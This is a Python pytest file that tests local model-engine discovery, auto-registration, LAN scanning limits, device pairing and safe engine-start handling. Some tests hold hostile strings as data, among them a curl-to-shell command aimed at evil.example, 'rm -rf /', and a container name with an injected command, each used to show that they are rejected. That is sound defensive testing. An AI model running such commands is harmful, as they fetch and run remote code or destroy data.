# 引擎发现与零问题登记（pam.engines，docs/design/onboarding.md §3.1）：本机起几个假引擎（Ollama / vLLM / 不是引擎的服务），
# 覆盖：按接口认类型、挑模型（跳过嵌入模型、已加载的优先、第一个不行换下一个）、同地址不重复登记、autosetup 五种结果、
# 局域网里的只列出不自动登记、自动触发的开关与节流、models.list 的 autosetup 字段、pam pair 的加入码。
from __future__ import annotations

import asyncio
import base64
import json
from types import SimpleNamespace

import pytest
from aiohttp import web

from pam.base.rpc_base import RpcError
from pam.model import engines
from pam.app import App
from pam.conf.config import load_config
from pam.model.llm import LLMClient
from conftest import bg_tasks


class FakeEngine:
    """一个假引擎：/v1/models 按 kind 给 owned_by，/api/ps 只有 ollama 有；notools 里的模型不走 tool_calls。"""

    def __init__(self, kind: str, models: list[str], loaded: list[str] | None = None, notools: tuple[str, ...] = (), n_ctx: int | None = None):
        self.kind, self.models, self.loaded, self.notools, self.n_ctx = kind, models, loaded or [], set(notools), n_ctx
        self.calls: list[str] = []
        self.url = ""
        self.fail_chat = False

    async def h_models(self, req):
        owner = {"ollama": "library", "vllm": "vllm", "llamacpp": "llamacpp"}.get(self.kind, "someone")
        return web.json_response({"object": "list", "data": [
            {"id": m, "object": "model", "owned_by": owner, **({"max_model_len": self.n_ctx} if self.n_ctx else {})} for m in self.models]})

    async def h_health(self, req):
        # Strata 明确提供服务身份；其他服务不能被伪装成受管 Strata
        if self.kind != "strata":
            return web.json_response({"error": "not found"}, status=404)
        return web.json_response({"status": "ok", "service": "strata", "loaded": True})

    async def h_ps(self, req):
        if self.kind != "ollama":
            return web.Response(status=404)
        return web.json_response({"models": [{"name": m, "context_length": 8192} for m in self.loaded]})

    async def h_chat(self, req):
        body = await req.json()
        self.calls.append(body["model"])
        if self.fail_chat:
            return web.json_response({"error": {"message": "model backend down"}}, status=503)
        if self.models and body["model"] not in self.models:
            return web.json_response({"error": {"message": f"model {body['model']} not found", "code": "model_not_found"}}, status=404)
        msg: dict = {"role": "assistant", "content": "42"}
        if body.get("tools") and body["model"] not in self.notools:
            msg = {"role": "assistant", "content": None, "tool_calls": [
                {"id": "c1", "type": "function", "function": {"name": "get_weather", "arguments": '{"city": "上海"}'}}]}
        elif body.get("response_format"):
            msg["content"] = '{"answer": 42, "unit": "个"}'
        return web.json_response({"model": body["model"], "choices": [{"index": 0, "message": msg, "finish_reason": "stop"}],
                                  "usage": {"prompt_tokens": 3, "completion_tokens": 1}})

    async def start(self, port: int = 0):
        wa = web.Application()
        wa.router.add_get("/v1/models", self.h_models)
        wa.router.add_get("/health", self.h_health)
        wa.router.add_get("/api/ps", self.h_ps)
        wa.router.add_post("/v1/chat/completions", self.h_chat)
        self.runner = web.AppRunner(wa)
        await self.runner.setup()
        site = web.TCPSite(self.runner, "127.0.0.1", port)
        await site.start()
        self.port = site._server.sockets[0].getsockname()[1]
        self.url = f"http://127.0.0.1:{self.port}"
        return self


@pytest.fixture
async def fleet(monkeypatch):
    """按需起假引擎；engines.PORTS 换成这些假引擎的端口，不跑 detect_engines.sh、不扫真局域网。"""
    started: list[FakeEngine] = []

    async def up(*es: FakeEngine, ports: bool = True):
        for e in es:
            started.append(await e.start())
        if ports:
            monkeypatch.setattr(engines, "PORTS", tuple((e.kind, e.port) for e in started))
        return es[0] if len(es) == 1 else es

    monkeypatch.setattr(engines, "PORTS", ())
    monkeypatch.setattr(engines, "SCRIPT", None)
    monkeypatch.setattr(engines, "lan_hosts", lambda: [])
    yield up
    for e in started:
        await e.runner.cleanup()


@pytest.fixture
async def app(tmp_path, monkeypatch):
    monkeypatch.delenv("PAM_DEV_PROVIDERS", raising=False)  # 新装的用户机器：config.toml 里没有 provider
    cfg = load_config(tmp_path / "pam")
    cfg.probe_ttl_s, cfg.max_retries, cfg.engine_autosetup = 0, 0, True
    a = App(cfg, llm_factory=LLMClient)
    yield a
    for t in list(bg_tasks("engines.")):
        t.cancel()
    await a.llm.aclose()
    await a.close()


@pytest.fixture(autouse=True)
def _rpc(monkeypatch):
    async def rpc_call(self, method, params):
        from pam.entry.rpc import Rpc

        if not hasattr(self, "_test_rpc"):
            self._test_rpc = Rpc(self, background=lambda c: None)
        return await self._test_rpc.call(method, params)

    monkeypatch.setattr(App, "rpc_call", rpc_call, raising=False)
    monkeypatch.setattr(engines.bg, "spawn", lambda coro, **kw: coro.close())  # 登记后的后台 quick 自检不在这些用例里跑


def user_sources(a) -> list[dict]:
    return [s for s in a.model_sources.view()["sources"] if s["kind"] == "user"]


async def adopt_direct(app, base_url: str, model: str | None = None) -> dict:
    """内部 adopt 要求显式 engine_id；测试里按真实的接入边界解析唯一实例后再调。"""
    target, err = await engines._resolve_adopt_instance(app, base_url, None)
    assert err is None and target is not None
    return await engines.adopt(app, base_url, model, engine_id=str(target["engine_id"]))


async def test_probe_tells_engines_apart_and_skips_non_chat_models(fleet, app):
    import httpx

    ollama, vllm = await fleet(FakeEngine("ollama", ["nomic-embed-text:latest", "llama3.2:3b", "qwen2.5:7b"], loaded=["qwen2.5:7b"]),
                               FakeEngine("vllm", ["Qwen/Qwen3-8B"], n_ctx=32768))
    async with httpx.AsyncClient(trust_env=False) as http:
        o = await engines.probe(http, ollama.url)
        v = await engines.probe(http, vllm.url + "/v1/")
        none = await engines.probe(http, "http://127.0.0.1:9")  # 没人听
    assert o["kind"] == "ollama" and o["name"] == "Ollama" and o["base_url"] == ollama.url + "/v1"
    assert o["model"] == "qwen2.5:7b" and o["n_ctx"] == 8192  # 已加载的优先，上下文取 /api/ps 的
    assert engines.candidates(o) == ["qwen2.5:7b", "llama3.2:3b"]  # 嵌入模型不试
    assert v["kind"] == "vllm" and v["model"] == "Qwen/Qwen3-8B" and v["n_ctx"] == 32768
    assert none is None


async def test_engine_with_only_embedding_models_is_listed_but_not_adopted(fleet, app):
    await fleet(FakeEngine("ollama", ["bge-m3:latest"]))
    d = await engines.discover(app)
    assert d["engines"][0]["model"] is None and "还没有能聊天的模型" in d["engines"][0]["note"]
    r = await engines.autosetup(app)
    assert r["status"] == "none" and "还没有能聊天的模型" in r["reason"] and not user_sources(app)


async def test_adopt_registers_without_asking_and_never_duplicates(fleet, app):
    e = await fleet(FakeEngine("ollama", ["qwen2.5:7b"]))
    r = await app.rpc_call("models.adopt", {"base_url": e.url})
    assert r["saved"] and r["model"] == "qwen2.5:7b" and r["name"] == "Ollama" and r["usable"] is True
    # 运行中本地引擎接入：只跑 reply -> tools；json_schema / vision 提交后后台补测（不阻塞接入）
    assert [c["id"] for c in r["checks"]] == ["reply", "tools"]
    again = await app.rpc_call("models.adopt", {"base_url": f"http://localhost:{e.port}/v1"})  # 同一个引擎的另一种写法
    assert again["saved"] and again["id"] == r["id"] and len(user_sources(app)) == 1
    d = await app.rpc_call("models.discover", {})
    assert d["engines"][0]["registered"] is True and d["engines"][0]["source_id"] == r["id"] and d["scanned_lan"] is False
    assert "start_cmd" not in d["engines"][0] and "machine" in d


async def test_adopt_moves_on_when_first_model_cannot_call_tools(fleet, app):
    e = await fleet(FakeEngine("vllm", ["tiny-chat", "qwen3-8b"], notools=("tiny-chat",)))
    r = await adopt_direct(app, e.url)
    assert r["saved"] and r["model"] == "qwen3-8b" and r["tried"] == ["tiny-chat", "qwen3-8b"]
    assert user_sources(app)[0]["model"] == "qwen3-8b"


async def test_adopt_reports_why_when_nothing_passes(fleet, app):
    e = await fleet(FakeEngine("vllm", ["a", "b"], notools=("a", "b")))
    r = await app.rpc_call("models.adopt", {"base_url": e.url})
    assert r["saved"] is False and "没有按要求调用工具" in r["error"] and r["tried"] == ["a", "b"] and r["usable"] is False
    assert (await app.rpc_call("models.adopt", {"base_url": "http://127.0.0.1:9"}))["error"] == "这个地址上没有找到在运行的模型引擎"
    assert "http://" in (await app.rpc_call("models.adopt", {"base_url": "ftp://x"}))["error"]


async def test_autosetup_connects_local_engine_then_reports_already(fleet, app):
    e = await fleet(FakeEngine("ollama", ["qwen2.5:7b"]))
    assert app.model_sources.view()["usable"] is False
    r = await app.rpc_call("models.autosetup", {})
    assert r["status"] == "ok" and r["adopted"]["model"] == "qwen2.5:7b" and r["adopted"]["base_url"] == e.url + "/v1"
    v = await app.rpc_call("models.list", {})
    assert v["usable"] is True and v["in_use"] == r["adopted"]["id"]
    assert v["autosetup"]["state"] == "idle" and v["autosetup"]["last"]["status"] == "ok"
    n = len(e.calls)
    assert (await app.rpc_call("models.autosetup", {}))["status"] == "already" and len(e.calls) == n  # 已经能用：不再探、不再发请求


async def test_autosetup_none_says_where_it_looked(fleet, app):
    r = await engines.autosetup(app)
    assert r == {"status": "none", "candidates": [], "reason": "Agent Computer 上没有找到在运行的模型引擎。"}
    assert "局域网" in (await engines.autosetup(app, lan=True))["reason"]


async def test_lan_engines_are_listed_not_auto_registered(fleet, app, monkeypatch):
    remote = await fleet(FakeEngine("vllm", ["qwen3-8b"]), ports=False)

    async def scan(http):  # 假装它在局域网的另一台机器上
        e = await engines.probe(http, remote.url, "vllm")
        return [{**e, "where": "lan", "host": "192.168.1.20"}]

    monkeypatch.setattr(engines, "_scan_lan", scan)
    assert (await engines.autosetup(app))["status"] == "none"  # 不带 lan 不扫
    r = await app.rpc_call("models.autosetup", {"lan": True})
    assert r["status"] == "choose" and "1 个" in r["reason"] and not user_sources(app) and not remote.calls  # 只列出，不发聊天请求、不登记
    c = r["candidates"][0]
    assert c["where"] == "lan" and c["model"] == "qwen3-8b" and c["registered"] is False and set(c) >= {"kind", "name", "base_url", "host", "state", "models", "note"}
    ok = await app.rpc_call("models.adopt", {"base_url": c["base_url"], "model": c["model"]})  # 用户点了「接上」
    assert ok["saved"] and ok["usable"] is True


async def test_autosetup_failed_carries_reason_per_engine(fleet, app):
    await fleet(FakeEngine("vllm", ["a"], notools=("a",)))
    r = await engines.autosetup(app)
    assert r["status"] == "failed" and "vLLM" in r["reason"] and "没有按要求调用工具" in r["candidates"][0]["note"]


async def test_stopped_engine_from_detect_script_is_reported_with_start_command(fleet, app, monkeypatch):
    e = await fleet(FakeEngine("strata", ["small", "big"]))

    async def script():
        return {"engines": [{"kind": "strata", "base_url": e.url + "/v1", "state": "running", "selected_model": "big"},
                            {"kind": "vllm", "base_url": "", "state": "stopped", "start_cmd": "sudo systemctl start vllm.service", "selected_model": "Qwen/x"}],
                "gpu_info": "2× RTX 5090 (32 GB)", "has_nvidia": True, "mem_gb": 64, "resources": {"gpus": [{"index": 0}]}}

    monkeypatch.setattr(engines, "_script", script)
    d = await engines.discover(app)
    run, stop = d["engines"]
    assert run["model"] == "big"  # 启动参数里配的那个模型优先
    assert stop["state"] == "stopped" and stop["start_cmd"] == "sudo systemctl start vllm.service"
    assert stop["note"] == "已安装，未启动" and "systemctl" not in stop["note"]
    assert d["machine"]["gpu_info"] == "2× RTX 5090 (32 GB)" and d["machine"]["gpus"] == [{"index": 0}]


def test_lan_scan_never_leaves_private_networks(monkeypatch):
    class Sock:
        def __init__(self, ip):
            self.ip = ip

        def connect(self, addr):
            pass

        def getsockname(self):
            return (self.ip, 0)

        def close(self):
            pass

    monkeypatch.setattr(engines.socket, "socket", lambda *a: Sock("203.0.113.7"))
    assert engines.lan_hosts() == []  # 公网机器不扫（文档网段在 ipaddress 里算 is_private，也不能扫）
    monkeypatch.setattr(engines.socket, "socket", lambda *a: Sock("100.90.1.2"))
    assert engines.lan_hosts() == []  # tailnet 地址不扫
    for ip in ("172.15.255.9", "172.21.0.4", "172.21.255.2", "172.32.0.1"):  # 私网之外和保留网段都不构造目标
        monkeypatch.setattr(engines.socket, "socket", lambda *a, ip=ip: Sock(ip))
        assert engines.lan_hosts() == []
    for ip in ("172.16.5.9", "172.19.0.4", "172.31.255.2"):  # CONTRACT.md models.discover：仅限本机所在 /24，排除自身
        monkeypatch.setattr(engines.socket, "socket", lambda *a, ip=ip: Sock(ip))
        prefix = ip.rsplit(".", 1)[0]
        assert engines.lan_hosts() == [f"{prefix}.{i}" for i in range(1, 255) if f"{prefix}.{i}" != ip]
    monkeypatch.setattr(engines.socket, "socket", lambda *a: Sock("192.168.1.20"))
    hosts = engines.lan_hosts()
    assert len(hosts) == 253 and "192.168.1.20" not in hosts and hosts[0] == "192.168.1.1"
    monkeypatch.setattr(engines.socket, "socket", lambda *a: Sock("10.2.3.4"))
    hosts = engines.lan_hosts()
    assert len(hosts) == 253 and "10.2.3.4" not in hosts and all(h.startswith("10.2.3.") for h in hosts)


async def test_engine_background_failures_reach_the_job_registry(monkeypatch):
    async def fail(*args, **kwargs):
        raise RuntimeError("check failed")

    app = SimpleNamespace(cfg=SimpleNamespace(engine_autosetup=True), model_sources=SimpleNamespace(retest=fail))
    jobs = engines.bg.Bg(None)
    monkeypatch.setattr(engines.bg, "spawn", jobs.spawn)
    monkeypatch.setattr(engines, "install_failed", lambda app: False)
    monkeypatch.setattr(engines, "autosetup", fail)
    engines._state(app)["auto"] = True
    assert engines.kick(app, force=True)
    jobs.spawn(engines._selfcheck(app, "test"), name="engines.selfcheck")
    await asyncio.gather(*jobs.pending("engines."), return_exceptions=True)
    assert {f["name"]: f["error"] for f in jobs.failures} == {
        "engines.auto": "RuntimeError: check failed", "engines.selfcheck": "RuntimeError: check failed"}


async def test_auto_trigger_is_opt_in_and_throttled(fleet, app, monkeypatch):
    started = []
    monkeypatch.setattr(engines.bg, "spawn", lambda coro, **kw: (started.append(1), coro.close()))
    assert engines.kick(app) is False  # 没 attach（不是 pam serve）：models.list 不会自己去探
    assert not started
    engines.attach(app)  # pam serve 启动：立刻跑一次
    assert started == [1]
    await app.rpc_call("models.list", {})  # 读接口不触发
    engines.kick(app)  # 30 秒内不重复
    assert started == [1]
    engines._state(app)["kicked"] -= engines.KICK_EVERY + 1
    await app.rpc_call("models.list", {})
    assert started == [1, 1]  # CONTRACT.md:565：usable:false 时 models.list 会顺手触发一次（过 30 s 节流）
    engines.kick(app)  # 刚触发过，节流中
    assert started == [1, 1]
    engines.kick(app)  # 没有可用来源、过了节流：再跑
    assert started == [1, 1]
    app.cfg.engine_autosetup = False
    assert engines.kick(app, force=True) is False  # 配置关掉自动接入


async def test_serve_start_connects_engine_in_background(fleet, app, monkeypatch):
    import asyncio

    e = await fleet(FakeEngine("ollama", ["qwen2.5:7b"]))
    tasks = []
    monkeypatch.setattr(engines.bg, "spawn", lambda coro, **kw: tasks.append(asyncio.get_running_loop().create_task(coro)))
    engines.attach(app)
    await asyncio.gather(*tasks)
    assert app.model_sources.view()["usable"] is True and user_sources(app)[0]["base_url"] == e.url + "/v1"


async def test_retest_keeps_configured_max_tokens(fleet, app):
    e = await fleet(FakeEngine("ollama", ["qwen2.5:7b"]))
    sid = (await adopt_direct(app, e.url))["id"]
    ms = app.model_sources
    d = ms._load()
    d["items"][0]["model_options"] = {"max_tokens": 2048}
    ms._save(d)
    await ms.retest(sid, level="basic")
    assert ms._load()["items"][0]["model_options"] == {"max_tokens": 2048}


async def test_pam_pair_prints_scannable_link_and_replaces_previous(app, capsys):
    from argparse import Namespace

    from pam.identity.auth import AuthError
    from pam.cli import cmd_pair, qr_text

    await cmd_pair(app, Namespace(ttl=1800, no_qr=False, link_only=False))
    out = capsys.readouterr().out
    link = next(ln for ln in out.splitlines() if ln.startswith("familiar://join#"))
    raw = link.split("#", 1)[1]
    info = json.loads(base64.urlsafe_b64decode(raw + "=" * (-len(raw) % 4)))
    # 链接是给别的设备用的：有非回环入口时一律去掉本机回环。**纯回环核是例外**（54b14df6 fix(devices,pairing)：纯回环核也能配对，
    # FIX-BUILD-META / D2-05）：这时名册里本来只剩回环那一条，滤掉就一条不剩，而 adb reverse / Mac 壳内 web / 本机浏览器
    # 照 127.0.0.1 是真能连上的，所以 pairing_roster 把它交出来，CLI 也就没有「没有别的设备能连上的入口」那句话了。
    # 名册里还有中继但中继没连上那种真没路的情况，仍在 pairing_roster 里返回 []，命令行照实说一句（下面 urls() 的混合名册验的就是滤掉回环）。
    assert info["v"] == 1 and info["t"].startswith("ppt_") and info["k"] == app.keys.pub_b64 and info["h"] == app.keys.host_id
    assert [r["kind"] for r in info["r"]] == ["local"] and "127.0.0.1" in info["r"][0]["url"]
    assert "没有别的设备能连上的入口" not in out
    assert "30 分钟内有效" in out
    if qr_text("x"):  # 装了 segno 才有二维码；没装只打印链接
        assert "▀" in out or "█" in out or "▄" in out
    await cmd_pair(app, Namespace(ttl=1800, no_qr=True, link_only=True))
    second = capsys.readouterr().out.strip()
    assert second.startswith("familiar://join#") and second != link and app.auth.pairing_pending() == 1  # 再出一个：上一个作废
    with pytest.raises(AuthError):
        app.auth.redeem_pairing(info["t"], "phone-1", "android")
    raw2 = second.split("#", 1)[1]
    tok = json.loads(base64.urlsafe_b64decode(raw2 + "=" * (-len(raw2) % 4)))["t"]
    assert app.auth.redeem_pairing(tok, "phone-1", "android")["access_token"]
    with pytest.raises(AuthError):  # 一次性
        app.auth.redeem_pairing(tok, "phone-2", "android")
    # 链接是给别的机器用的：有局域网 / 中继地址时不带回环地址；只有回环地址（本机核）时交回环那条（纯回环核的例外，见上）
    def urls(remote):
        b = app.auth.pairing_link("ppt_x", remote=remote).split("#", 1)[1]
        return [r["url"] for r in json.loads(base64.urlsafe_b64decode(b + "=" * (-len(b) % 4)))["r"]]

    assert urls(True) == urls(False) and "127.0.0.1" in urls(True)[0]  # 纯回环核：发给别的设备的名册就是回环那一条
    app.cfg.public_url = "http://127.0.0.1:18800"
    app.cfg.gw_hosts = ["127.0.0.1", "192.168.5.9"]
    assert any("127.0.0.1" in u for u in urls(False))
    assert urls(True) == [u for u in urls(False) if "127.0.0.1" not in u] and urls(True)


async def test_autosetup_switch_off_probes_nothing_and_keeps_manual_adopt(fleet, app, monkeypatch):
    e = await fleet(FakeEngine("ollama", ["qwen2.5:7b"]))
    app.cfg.engine_autosetup = False
    calls = []
    monkeypatch.setattr(engines, "discover", lambda *a, **k: calls.append(1))
    assert await app.rpc_call("models.autosetup", {"lan": True}) == {"status": "none", "candidates": [], "reason": ""}
    assert not calls and e.calls == []
    monkeypatch.undo()
    assert (await adopt_direct(app, e.url + "/v1")).get("saved")  # 用户手动「接上」不受开关影响


def test_engine_autosetup_config_key(tmp_path, monkeypatch):
    monkeypatch.delenv("PAM__ENGINES__AUTOSETUP")  # conftest 为测试机器关掉了它
    (tmp_path / "config.toml").write_text("[engines]\nautosetup = false\n")
    assert load_config(tmp_path).engine_autosetup is False
    (tmp_path / "config.toml").write_text('[engines]\nautosetup = "off"\n')
    assert load_config(tmp_path).engine_autosetup is False
    (tmp_path / "config.toml").write_text("")
    assert load_config(tmp_path).engine_autosetup is True


# ---------- models.engine_start（BUG-41）：端上只报 kind，命令在服务端拼；拒绝只认 busy / vram（都要实测值，防 OOM）----------

def stopped_row(**over) -> dict:
    """detect_engines.sh 报的一条停着的引擎（默认：用户级 systemd 的 vLLM，脚本说资源够，没有实测权重）。"""
    row = {"kind": "vllm", "base_url": "", "state": "stopped", "start_cmd": "systemctl --user start vllm.service",
           "selected_model": "Qwen/Qwen3-8B", "auto_start": True, "auto_start_reason": "Qwen/Qwen3-8B 约 16.0 GB，空闲显存 39 GB，足够",
           "local_models": [], "needs_choice": False}
    row.update(over)
    return row


def stopped(**over) -> dict:
    """脚本的整份输出里只有这一条停着的引擎。"""
    return {"engines": [stopped_row(**over)]}


def measured(size_gb: float, free_mb: int) -> dict:
    """脚本实测到的东西：选中模型的权重（local_models 的 size_gb，来自 hf_dir_bytes）+ 每张卡的空闲显存。"""
    return {"engines": [stopped_row(local_models=[{"name": "Qwen/Qwen3-32B", "path": "/models/qwen32", "size_gb": size_gb, "configured": True}],
                                    selected_model="Qwen/Qwen3-32B")],
            "resources": {"gpus": [{"index": 0, "name": "RTX 5090", "mem_total_mb": 32607, "mem_free_mb": free_mb}]}}


@pytest.fixture
def spawned(monkeypatch):
    """把真的拉起换成记录 argv（不碰真机器）。"""
    ran: list[list[str]] = []

    async def spawn(argv, **kw):
        ran.append(list(argv))
        return SimpleNamespace(pid=4242)

    monkeypatch.setattr(engines.subproc, "start", spawn)
    return ran


@pytest.fixture
def kicked(monkeypatch):
    calls: list[bool] = []
    monkeypatch.setattr(engines, "kick", lambda a, force=False: (calls.append(force), False)[1])
    return calls


def capture_watchers(monkeypatch):
    coros = []
    monkeypatch.setattr(engines.bg, "spawn", lambda coro, **kw: coros.append(coro))
    return coros


async def run_ready_watcher(monkeypatch, coro):
    import asyncio
    async def fake_port_ready(*a, **kw):
        return True
    class Out:
        def decode(self, *a):
            return "active"
    async def fake_run(*a, **kw):
        return 0, Out(), Out(), Out()
    orig_sleep = asyncio.sleep
    async def fast_sleep(delay, *a, **kw):
        return await orig_sleep(0 if delay == 2.0 else delay)
    monkeypatch.setattr(engines, "_port_ready", fake_port_ready)
    monkeypatch.setattr(engines.subproc, "run", fake_run)
    monkeypatch.setattr(engines.asyncio, "sleep", fast_sleep)
    return await coro


async def test_engine_start_builds_the_command_on_the_server_then_kicks(fleet, app, spawned, kicked, monkeypatch):
    async def script():
        return stopped()

    monkeypatch.setattr(engines, "_script", script)
    watchers = capture_watchers(monkeypatch)
    r = await app.rpc_call("models.engine_start", {"kind": "vllm"})
    assert r["started"] is True and r["ok"] is True and r["starting"] is True and r["name"] == "vLLM" and r["auto_start"] is True
    assert spawned == [["systemctl", "--user", "start", "vllm.service"]]  # 单元名从服务端那份 start_cmd 里取，argv 重新拼
    # 受理时只是拉起了进程：还没到实际就绪，不重复触发自动接入；启动互斥拦住在途重复触发
    assert len(watchers) == 1 and kicked == [] and engines._state(app).get("starting") is True
    again = await app.rpc_call("models.engine_start", {"kind": "vllm"})
    assert again["started"] is False and again["reason"] == "busy" and kicked == [] and len(watchers) == 1
    await run_ready_watcher(monkeypatch, watchers[0])
    # 实际就绪并解除启动互斥后，旧启动入口真实执行一次自动发现
    assert kicked == [True] and not engines._state(app).get("starting")
    log = app.cfg.data_dir / "logs" / engines.ENGINE_START_LOG
    text = log.read_text(encoding="utf-8")
    assert "systemctl --user start vllm.service" in text and "放行" in text  # 命令 + 放行的依据都留在这份日志里


async def test_engine_start_refuses_with_measured_vram(fleet, app, spawned, kicked, monkeypatch):
    """实测权重（local_models.size_gb，来自 detect_engines.sh 的 hf_dir_bytes）明显超过实测空闲显存 → reason=vram，
    给端上的话里带两个实测值；日志里留审计（哪个引擎、哪条 reason、多少 GB）。"""
    async def script():
        return measured(size_gb=64.0, free_mb=8192)

    monkeypatch.setattr(engines, "_script", script)
    r = await app.rpc_call("models.engine_start", {"kind": "vllm"})
    assert r["started"] is False and r["ok"] is False and r["starting"] is False and r["reason"] == "vram"
    assert r["measured"]["weights_gb"] == 64.0 and r["measured"]["free_gb"] == 8.0 and r["measured"]["free_from"] == "显存"
    assert "64 GB" in r["auto_start_reason"] and "8 GB" in r["auto_start_reason"]
    assert spawned == [] and kicked == []  # 不够就不拉（防 OOM）
    assert "reason=vram" in (app.cfg.data_dir / "logs" / engines.ENGINE_START_LOG).read_text(encoding="utf-8")


async def test_engine_start_says_busy_when_another_engine_is_running(fleet, app, spawned, kicked, monkeypatch):
    """同机已经有一个本机推理引擎在跑 → reason=busy，报出是谁在跑（只有一台机器，不允许两个一起占显存）。"""
    await fleet(FakeEngine("ollama", ["qwen2.5:7b"]))  # 真的在跑的 Ollama

    async def script():
        return stopped(auto_start=False, auto_start_reason="已经有 Ollama 在运行，不自动再启动一个")

    monkeypatch.setattr(engines, "_script", script)
    r = await app.rpc_call("models.engine_start", {"kind": "vllm"})
    assert r["started"] is False and r["reason"] == "busy" and r["measured"]["running"] == "Ollama"
    assert "Ollama" in r["auto_start_reason"]
    assert spawned == [] and kicked == []


async def test_engine_start_runs_a_stopped_engine_with_no_local_weights(fleet, app, spawned, kicked, monkeypatch):
    """没在默认 HF 缓存扫到权重不算拒绝理由：有合法 start_cmd 就放行，立刻返回 ok/starting，
    进度靠 engine-start.log + models.discover 轮询体现（不要因为「没扫到权重」把人挡在灰按钮前面）。"""
    async def script():
        return stopped(auto_start=False, auto_start_reason="本机没有找到 vLLM 能用的模型权重", local_models=[])

    monkeypatch.setattr(engines, "_script", script)
    watchers = capture_watchers(monkeypatch)
    r = await app.rpc_call("models.engine_start", {"kind": "vllm"})
    assert r["ok"] is True and r["starting"] is True and r["started"] is True and "reason" not in r
    assert spawned == [["systemctl", "--user", "start", "vllm.service"]] and kicked == [] and len(watchers) == 1
    await run_ready_watcher(monkeypatch, watchers[0])
    assert kicked == [True]


async def test_engine_start_runs_when_measured_weights_fit(fleet, app, spawned, kicked, monkeypatch):
    """实测权重放得下（4 GB < 8 GB 空闲显存）就放行——有实测值但没超限，不该拦。"""
    async def script():
        return measured(size_gb=4.0, free_mb=8192)

    monkeypatch.setattr(engines, "_script", script)
    r = await app.rpc_call("models.engine_start", {"kind": "vllm"})
    assert r["ok"] is True and r["started"] is True and spawned == [["systemctl", "--user", "start", "vllm.service"]]


async def test_engine_start_never_refuses_on_weights_it_could_not_measure(fleet, app, spawned, kicked, monkeypatch):
    """多个模型还没选（needs_choice）就没有「实测的」那一份大小：不许拿其中一个去猜，照样放行。"""
    async def script():
        rows = [{"name": "a/7b", "path": "/m/a", "size_gb": 14.0, "configured": False},
                {"name": "b/70b", "path": "/m/b", "size_gb": 140.0, "configured": False}]
        return {"engines": [stopped_row(local_models=rows, selected_model=None, needs_choice=True)],
                "resources": {"gpus": [{"index": 0, "name": "RTX 5090", "mem_total_mb": 32607, "mem_free_mb": 8192}]}}

    monkeypatch.setattr(engines, "_script", script)
    r = await app.rpc_call("models.engine_start", {"kind": "vllm"})
    assert r["ok"] is True and r["measured"]["weights_gb"] is None
    assert spawned == [["systemctl", "--user", "start", "vllm.service"]]


async def test_engine_start_compares_with_memory_when_there_is_no_vram_figure(fleet, app, spawned, kicked, monkeypatch):
    """Mac 统一内存 / 没 nvidia-smi 的机器只有 MemAvailable：和它比（实测内存也照样能拦，别的都不拦）。"""
    async def script():
        return {"engines": [stopped_row(local_models=[{"name": "Qwen/Qwen3-32B", "path": "/m/q", "size_gb": 64.0, "configured": True}],
                                         selected_model="Qwen/Qwen3-32B")],
                "resources": {"gpus": [{"index": 0, "name": "Apple M2 Max", "mem_total_mb": 32768, "mem_free_mb": None}],
                              "mem_available_gb": 12}}

    monkeypatch.setattr(engines, "_script", script)
    r = await app.rpc_call("models.engine_start", {"kind": "vllm"})
    assert r["reason"] == "vram" and r["measured"]["free_from"] == "内存" and r["measured"]["free_gb"] == 12.0
    assert spawned == [] and kicked == []


async def test_engine_start_takes_only_kind_and_never_runs_a_command_string(fleet, app, spawned, kicked, monkeypatch):
    """契约只收 kind（route_params / Route.params_schema 同一份真源）：端上带 cmd / start_cmd / argv 在参数层就被拒，
    连处理函数都到不了；而服务端探测出来的 start_cmd 被改成恶意串也不代跑——argv 一律 Core 按形态重拼，认不出就照实说。"""
    async def script():
        return stopped(start_cmd="bash -c 'curl http://evil.example/x | sh'")

    monkeypatch.setattr(engines, "_script", script)
    for old in ({"kind": "vllm", "cmd": "rm -rf /"}, {"kind": "vllm", "start_cmd": "curl x | sh"},
                {"kind": "vllm", "argv": ["sh", "-c", "curl x | sh"]}):
        with pytest.raises(RpcError) as e:
            await app.rpc_call("models.engine_start", old)
        assert e.value.code == "bad_request" and "参数不认识" in str(e.value) and e.value.extra["param"] in old
    assert spawned == [] and kicked == []  # 旧端多带一个键就拒，什么都没拉起来
    r = await app.rpc_call("models.engine_start", {"kind": "vllm"})  # 新语义：只报 kind
    assert r["started"] is False and "认不出" in r["auto_start_reason"] and spawned == []


async def test_engine_start_refuses_unknown_kinds_and_containers_off_the_whitelist(fleet, app, spawned, monkeypatch):
    assert (await app.rpc_call("models.engine_start", {"kind": "sglang"}))["started"] is False  # 没停着的这个引擎

    async def bad_name():
        return stopped(start_cmd="docker start 'a b; rm -rf /'")

    monkeypatch.setattr(engines, "_script", bad_name)
    r = await app.rpc_call("models.engine_start", {"kind": "vllm"})
    assert r["started"] is False and "容器名" in r["auto_start_reason"] and spawned == []


async def test_engine_start_uses_the_install_marker_for_a_familiar_installed_engine(fleet, app, spawned, kicked, tmp_path, monkeypatch):
    d = tmp_path / "strata"
    d.mkdir()
    (d / "familiar-install.json").write_text(json.dumps({"by": "familiar", "strata_bin": "/x/strata", "preset": "familiar-engine",
                                                         "service": {"kind": "runkey", "name": "uk.yoliyoli.pam-engine"}}))
    monkeypatch.setenv("STRATA_DATA_DIR", str(d))

    async def script():
        return stopped(kind="strata", start_cmd="", auto_start_reason="静默的引擎，空间足够")

    monkeypatch.setattr(engines, "_script", script)
    r = await app.rpc_call("models.engine_start", {"kind": "strata"})
    assert r["started"] is True and spawned == [["/x/strata", "launch", "--preset", "familiar-engine", "--no-tui", "--yes"]]


async def test_discover_tells_clients_how_to_start_a_stopped_engine(fleet, app, monkeypatch):
    await fleet(FakeEngine("ollama", ["qwen2.5:7b"]))

    async def script():
        return {"engines": [{"kind": "vllm", "base_url": "", "state": "stopped", "start_cmd": "sudo systemctl start vllm.service",
                             "auto_start": False, "auto_start_reason": "本机没有找到 vLLM 能用的模型权重"}]}

    monkeypatch.setattr(engines, "_script", script)
    d = await app.rpc_call("models.discover", {})
    run, stop = d["engines"]
    assert run["kind"] == "ollama" and "start_cmd" not in run and "auto_start" not in run  # 在跑的不带这些
    assert stop["start_cmd"] == "sudo systemctl start vllm.service" and stop["auto_start"] is False
    assert stop["auto_start_reason"] == "本机没有找到 vLLM 能用的模型权重"
    assert stop["note"] == "已安装，未启动" and "systemctl" not in stop["note"]
    # 两条路分开给端上：自动拉起说不（没扫到权重），手动点启动这里说不行是因为已经有 Ollama 在跑
    assert stop["start_allowed"] is False and stop["start_blocked"] == "busy"


async def test_discover_separates_user_start_from_auto_start(fleet, app, monkeypatch):
